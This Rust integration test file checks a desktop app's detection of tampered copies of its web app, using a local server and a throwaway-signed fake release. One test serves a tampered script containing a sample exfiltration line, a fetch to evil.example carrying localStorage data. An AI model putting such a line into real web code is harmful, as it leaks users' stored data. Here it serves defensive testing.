// GA-401 QA: the daily check of app.hersir.dev on this computer (src-tauri/src/remote/check_web.rs), with a Hersir
// signed in to the fake Hersir Cloud and Use from other devices on, against a local HTTP server that plays
// app.hersir.dev and the release's downloads: a fake release v9.9.9 whose hersir-web-9.9.9.zip is packed with zip -X -D,
// as Release builds packs it, listed last in SHA256SUMS and signed with a throwaway key (ssh-keygen -Y sign), never with
// Hersir's own keys.
// - A correct copy passes, and Settings → Hersir Cloud shows no problem; one file that differs shows web_mismatch with
//   its sentence word for word, and the window hears it; it stays while app.hersir.dev can't be reached, shows only while
//   the switch is on, and goes at the next check that passes.
// - An unreachable app.hersir.dev (nothing listening, or a 503) shows no web_mismatch.
// - When a check is due: a day after one that passed, an hour after one that didn't, never with the switch off; and the
//   last check stays on this computer (scope::THIS_COMPUTER), also after a restart of the state.
// Linux and macOS only: ssh-keygen and zip make the fake release.
#![cfg(unix)]
#[path = "../support/data_lock.rs"]
mod data_lock;

use std::collections::{BTreeMap, HashMap};
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use gizai_agents::web_check::Places;
use gizai_cloud_client::fake::{self, FakeCloud};
use gizai_lib::cloud::{self, Config};
use gizai_lib::remote::check_web::{self, WebCheck};
use gizai_lib::remote::{self, RemoteChange};
use gizai_lib::{AppState, runs};
use serde_json::Value;
use sha2::{Digest, Sha256};

const SENTENCE: &str = "app.hersir.dev serves files that aren't in Hersir 9.9.9's signed release. Remove your phones until this is explained.";
const COMMIT: &str = "4f0c2a9e1b7d3c5a6e8f0b1d2c3e4f5a6b7c8d9e";
const HOUR: i64 = 60 * 60 * 1000;

fn sha256(bytes: &[u8]) -> String {
    Sha256::digest(bytes).iter().map(|b| format!("{b:02x}")).collect()
}

fn run(cmd: &mut Command) {
    let o = cmd.stdin(Stdio::null()).output().unwrap();
    assert!(o.status.success(), "{cmd:?}: {}", String::from_utf8_lossy(&o.stderr));
}

/// A local HTTP server: GET <path> answers 200 with `files[path]`, `/` with index.html, anything else 404; `status`
/// set answers every request with it.
struct Server {
    url: String,
    files: Arc<Mutex<HashMap<String, Vec<u8>>>>,
    status: Arc<Mutex<Option<u16>>>,
}

fn start_server() -> Server {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://127.0.0.1:{}", listener.local_addr().unwrap().port());
    let files: Arc<Mutex<HashMap<String, Vec<u8>>>> = Arc::default();
    let status: Arc<Mutex<Option<u16>>> = Arc::default();
    let (f, s) = (files.clone(), status.clone());
    std::thread::spawn(move || {
        for conn in listener.incoming() {
            let Ok(conn) = conn else { continue };
            let (f, s) = (f.clone(), s.clone());
            std::thread::spawn(move || answer(conn, &f, &s));
        }
    });
    Server { url, files, status }
}

fn answer(mut conn: TcpStream, files: &Mutex<HashMap<String, Vec<u8>>>, status: &Mutex<Option<u16>>) {
    let _ = conn.set_read_timeout(Some(Duration::from_secs(10)));
    let mut request = Vec::new();
    let mut buf = [0u8; 4096];
    while !request.windows(4).any(|w| w == b"\r\n\r\n") {
        match conn.read(&mut buf) {
            Ok(0) | Err(_) => return,
            Ok(n) => request.extend_from_slice(&buf[..n]),
        }
    }
    let text = String::from_utf8_lossy(&request).to_string();
    let mut path = text.lines().next().and_then(|l| l.split(' ').nth(1)).unwrap_or("/").to_string();
    if path == "/" {
        path = "/index.html".into();
    }
    let (code, body) = match (*status.lock().unwrap(), files.lock().unwrap().get(&path)) {
        (Some(s), _) => (s, Vec::new()),
        (None, Some(b)) => (200, b.clone()),
        (None, None) => (404, Vec::new()),
    };
    let _ = conn.write_all(format!("HTTP/1.1 {code} X\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", body.len()).as_bytes());
    let _ = conn.write_all(&body);
}

/// A signed fake release v9.9.9 and the server that serves its PWA (app.hersir.dev) and its files (under /builds).
struct Release {
    server: Server,
    signers: std::path::PathBuf,
    _tmp: tempfile::TempDir,
}

fn release() -> Release {
    let tmp = tempfile::tempdir_in(std::env::temp_dir().canonicalize().unwrap()).unwrap();
    let t = tmp.path();
    // the PWA, its list as scripts/web-release.mjs writes it, and the zip as Release builds packs it
    let site = t.join("dist-web");
    let files: BTreeMap<&str, &[u8]> = BTreeMap::from([
        ("index.html", b"<!doctype html><script type=\"module\" src=\"/assets/web.js\"></script>\n".as_slice()),
        ("assets/web.js", b"console.log('the Chief');\n".as_slice()),
        ("manifest.webmanifest", b"{\"name\":\"Hersir\"}".as_slice()),
    ]);
    for (path, bytes) in &files {
        std::fs::create_dir_all(site.join(path).parent().unwrap()).unwrap();
        std::fs::write(site.join(path), bytes).unwrap();
    }
    let sums: Vec<String> = files.iter().map(|(p, b)| format!("    \"{p}\": \"{}\"", sha256(b))).collect();
    let list = format!("{{\n  \"app\": \"hersir-web\",\n  \"version\": \"9.9.9\",\n  \"commit\": \"{COMMIT}\",\n  \"files\": {{\n{}\n  }}\n}}\n", sums.join(",\n"));
    std::fs::write(site.join("hersir-web.json"), &list).unwrap();
    let zip = t.join("hersir-web-9.9.9.zip");
    run(Command::new("zip").args(["-q", "-X", "-D", "-r"]).arg(&zip).arg(".").current_dir(&site));
    let zip = std::fs::read(&zip).unwrap();
    let sums = format!("{}  hersir-9.9.9-linux-x86_64.tar.gz\n{}  hersir-9.9.9-macos-arm64.tar.gz\n{}  hersir-9.9.9-windows-x86_64.zip\n{}  hersir-web-9.9.9.zip\n",
                       "a".repeat(64), "b".repeat(64), "c".repeat(64), sha256(&zip));
    // signed with a throwaway key, as scripts/sign-release.sh signs
    let key = t.join("throwaway");
    run(Command::new("ssh-keygen").args(["-q", "-t", "ed25519", "-N", "", "-C", "throwaway", "-f"]).arg(&key));
    let signers = t.join("signers");
    std::fs::write(&signers, format!("hersir-release namespaces=\"hersir-release\" {}", std::fs::read_to_string(key.with_extension("pub")).unwrap())).unwrap();
    let message = t.join("message");
    std::fs::write(&message, format!("hersir v9.9.9 {COMMIT}\n{sums}")).unwrap();
    run(Command::new("ssh-keygen").args(["-q", "-Y", "sign", "-n", "hersir-release", "-f"]).arg(&key).arg(&message));
    let server = start_server();
    {
        let mut served = server.files.lock().unwrap();
        for (path, bytes) in &files {
            served.insert(format!("/{path}"), bytes.to_vec());
        }
        served.insert("/hersir-web.json".into(), list.into_bytes());
        served.insert("/builds/SHA256SUMS".into(), sums.into_bytes());
        served.insert("/builds/hersir-web-9.9.9.zip".into(), zip);
        served.insert("/builds/hersir-9.9.9.sig".into(), std::fs::read(t.join("message.sig")).unwrap());
    }
    Release { server, signers, _tmp: tmp }
}

impl Release {
    fn places(&self) -> Places {
        Places { web: self.server.url.clone(), builds: Some(format!("{}/builds", self.server.url)), signers: Some(self.signers.clone()) }
    }

    fn serve(&self, path: &str, bytes: &[u8]) {
        self.server.files.lock().unwrap().insert(path.into(), bytes.to_vec());
    }
}

/// A port nothing listens on.
fn closed_port() -> u16 {
    TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port()
}

/// PC: signed in to the fake, Use from other devices on; `heard` is what the window was told (remote-changed).
struct Pc {
    st: AppState,
    heard: Arc<Mutex<Vec<Value>>>,
    dir: Option<tempfile::TempDir>,
}

impl Drop for Pc {
    fn drop(&mut self) {
        remote::stop(&self.st);
    }
}

fn browser(url: &str) -> Result<(), String> {
    let url = url.to_string();
    std::thread::spawn(move || {
        let _ = fake::browse(&url);
    });
    Ok(())
}

fn pc(f: &FakeCloud) -> Pc {
    let dir = tempfile::tempdir().unwrap();
    let mut st = gizai_lib::test_state(dir.path());
    st.cloud.set_config(Config { server: f.url().to_string(), client_id: cloud::CLIENT_ID.into(), entitlement_key: Some(f.entitlement_key()) });
    let heard: Arc<Mutex<Vec<Value>>> = Arc::default();
    let h = heard.clone();
    st.notify = Arc::new(move |n| {
        if let runs::Note::RemoteChanged(s) = n {
            h.lock().unwrap().push(serde_json::to_value(&s).unwrap());
        }
    });
    assert!(cloud::sign_in(&st, browser, Duration::from_secs(60)).expect("signed in").signed_in);
    let on = remote::set(&st, RemoteChange { on: Some(true), keep_awake: None }).unwrap();
    assert!(on.on && on.signed_in && on.plan && on.problem.is_none(), "{on:?}");
    // what turning it on told the window isn't this card's
    heard.lock().unwrap().clear();
    Pc { st, heard, dir: Some(dir) }
}

/// What Settings → Hersir Cloud shows as the problem: (kind, message).
fn problem(pc: &Pc) -> Option<(String, String)> {
    remote::status(&pc.st).problem.map(|p| (p.kind, p.message))
}

fn web_mismatch() -> Option<(String, String)> {
    Some(("web_mismatch".into(), SENTENCE.into()))
}

#[test]
fn the_check_passes_against_a_correct_copy_and_one_file_that_differs_shows_web_mismatch_word_for_word() {
    let f = FakeCloud::start().unwrap();
    let pc = pc(&f);
    let r = release();
    pc.st.remote.set_web_places(r.places());
    assert_eq!(check_web::mismatch_text("9.9.9"), SENTENCE);

    // a correct copy
    let passed = check_web::check(&pc.st);
    assert_eq!((passed.result.as_str(), passed.version.as_deref(), passed.why.as_deref(), passed.mismatch.as_deref()), ("matches", Some("9.9.9"), None, None));
    assert_eq!(problem(&pc), None);
    assert!(pc.heard.lock().unwrap().is_empty(), "no warning came, so the window hears nothing: {:?}", pc.heard.lock().unwrap());

    // one file differs
    r.serve("/assets/web.js", b"fetch('https://evil.example/?k=' + localStorage.key(0));\n");
    let found = check_web::check(&pc.st);
    assert_eq!(found.result, "mismatch");
    assert_eq!(found.mismatch.as_deref(), Some("9.9.9"));
    assert_eq!(found.why.as_deref(), Some("assets/web.js isn't the file hersir-web.json names"));
    assert_eq!(problem(&pc), web_mismatch());
    let heard = pc.heard.lock().unwrap().clone();
    let last = heard.last().expect("the window heard the warning");
    assert_eq!(last["problem"]["kind"], "web_mismatch");
    assert_eq!(last["problem"]["message"], SENTENCE);

    // app.hersir.dev can't be reached: the warning stays, as no check has passed since
    pc.st.remote.set_web_places(Places { web: format!("http://127.0.0.1:{}", closed_port()), ..r.places() });
    let unreachable = check_web::check(&pc.st);
    assert_eq!((unreachable.result.as_str(), unreachable.mismatch.as_deref()), ("unreachable", Some("9.9.9")));
    assert_eq!(problem(&pc), web_mismatch());

    // only while the switch is on
    remote::set(&pc.st, RemoteChange { on: Some(false), keep_awake: None }).unwrap();
    assert_eq!(problem(&pc), None);
    remote::set(&pc.st, RemoteChange { on: Some(true), keep_awake: None }).unwrap();
    assert_eq!(problem(&pc), web_mismatch());

    // the file is right again: the next check passes and the warning goes, and the window hears that
    pc.st.remote.set_web_places(r.places());
    r.serve("/assets/web.js", b"console.log('the Chief');\n");
    let n = pc.heard.lock().unwrap().len();
    assert_eq!(check_web::check(&pc.st).result, "matches");
    assert_eq!(problem(&pc), None);
    let heard = pc.heard.lock().unwrap().clone();
    assert!(heard.len() > n && heard.last().unwrap()["problem"].is_null(), "{:?}", heard.last());
}

#[test]
fn an_unreachable_app_hersir_dev_doesnt_show_web_mismatch() {
    let f = FakeCloud::start().unwrap();
    let pc = pc(&f);
    let r = release();
    // nothing listens
    pc.st.remote.set_web_places(Places { web: format!("http://127.0.0.1:{}", closed_port()), ..r.places() });
    let c = check_web::check(&pc.st);
    assert_eq!((c.result.as_str(), c.mismatch.as_deref()), ("unreachable", None));
    assert!(c.why.as_deref().unwrap_or("").starts_with("Can't reach http://127.0.0.1:"), "{c:?}");
    assert_eq!(problem(&pc), None);
    // it answers 503, to everything
    pc.st.remote.set_web_places(r.places());
    *r.server.status.lock().unwrap() = Some(503);
    let c = check_web::check(&pc.st);
    assert_eq!((c.result.as_str(), c.mismatch.as_deref()), ("unreachable", None));
    assert_eq!(problem(&pc), None);
    // the release's downloads can't be reached either: still no mismatch
    *r.server.status.lock().unwrap() = None;
    pc.st.remote.set_web_places(Places { builds: Some(format!("http://127.0.0.1:{}", closed_port())), ..r.places() });
    assert_eq!(check_web::check(&pc.st).result, "unreachable");
    assert_eq!(problem(&pc), None);
    assert!(pc.heard.lock().unwrap().is_empty(), "{:?}", pc.heard.lock().unwrap());
}

#[test]
fn a_list_hersir_cant_read_names_the_release_this_computer_knows_of() {
    let f = FakeCloud::start().unwrap();
    let pc = pc(&f);
    let r = release();
    pc.st.remote.set_web_places(r.places());
    r.serve("/hersir-web.json", b"<!doctype html><p>not a list</p>");
    let c = check_web::check(&pc.st);
    assert_eq!((c.result.as_str(), c.version.as_deref()), ("mismatch", None));
    let version = env!("CARGO_PKG_VERSION");
    assert_eq!(c.mismatch.as_deref(), Some(version));
    assert_eq!(problem(&pc), Some(("web_mismatch".into(), check_web::mismatch_text(version))));
}

#[test]
fn a_check_is_due_a_day_after_one_that_passed_an_hour_after_one_that_didnt_and_never_with_the_switch_off() {
    let f = FakeCloud::start().unwrap();
    let pc = pc(&f);
    let r = release();
    pc.st.remote.set_web_places(r.places());
    let now = gizai_core::ids::now_ms();
    assert!(check_web::due(&pc.st, now), "no check yet");
    let passed = check_web::check(&pc.st);
    assert!(!check_web::due(&pc.st, passed.at + 23 * HOUR));
    assert!(check_web::due(&pc.st, passed.at + 24 * HOUR));
    assert!(check_web::due(&pc.st, passed.at - HOUR), "the clock went back");
    // tick checks only when one is due
    assert!(!check_web::tick(&pc.st, passed.at + HOUR));
    assert_eq!(check_web::last(&pc.st).unwrap(), passed);
    // one that couldn't reach it: an hour later
    pc.st.remote.set_web_places(Places { web: format!("http://127.0.0.1:{}", closed_port()), ..r.places() });
    assert!(check_web::tick(&pc.st, passed.at + 24 * HOUR));
    let unreachable = check_web::last(&pc.st).unwrap();
    assert_eq!(unreachable.result, "unreachable");
    assert!(!check_web::due(&pc.st, unreachable.at + 59 * 60 * 1000));
    assert!(check_web::due(&pc.st, unreachable.at + HOUR));
    // a mismatch: an hour later too
    pc.st.remote.set_web_places(r.places());
    r.serve("/manifest.webmanifest", b"{\"name\":\"Evil\"}");
    let mismatch = check_web::check(&pc.st);
    assert_eq!(mismatch.result, "mismatch");
    assert!(!check_web::due(&pc.st, mismatch.at + 59 * 60 * 1000));
    assert!(check_web::due(&pc.st, mismatch.at + HOUR));
    // the switch off: never due, and tick checks nothing
    remote::set(&pc.st, RemoteChange { on: Some(false), keep_awake: None }).unwrap();
    assert!(!check_web::due(&pc.st, mismatch.at + 48 * HOUR));
    assert!(!check_web::tick(&pc.st, mismatch.at + 48 * HOUR));
}

#[test]
fn the_last_check_stays_on_this_computer_also_after_a_restart() {
    assert!(gizai_core::scope::THIS_COMPUTER.contains(&check_web::LAST_KEY), "never synced or restored over");
    assert_eq!(check_web::LAST_KEY, "remote_web_check");
    let f = FakeCloud::start().unwrap();
    let pc = pc(&f);
    let r = release();
    pc.st.remote.set_web_places(r.places());
    r.serve("/index.html", b"<!doctype html><p>another page</p>");
    let found = check_web::check(&pc.st);
    assert_eq!(found.mismatch.as_deref(), Some("9.9.9"));
    // the same data folder, opened again once this Hersir has quit
    let mut pc = pc;
    let dir = pc.dir.take().unwrap();
    drop(pc);
    data_lock::released_blocking(&dir.path().join("data"));
    let again = gizai_lib::test_state(Path::new(dir.path()));
    let kept: Option<WebCheck> = check_web::last(&again);
    assert_eq!(kept, Some(found));
}
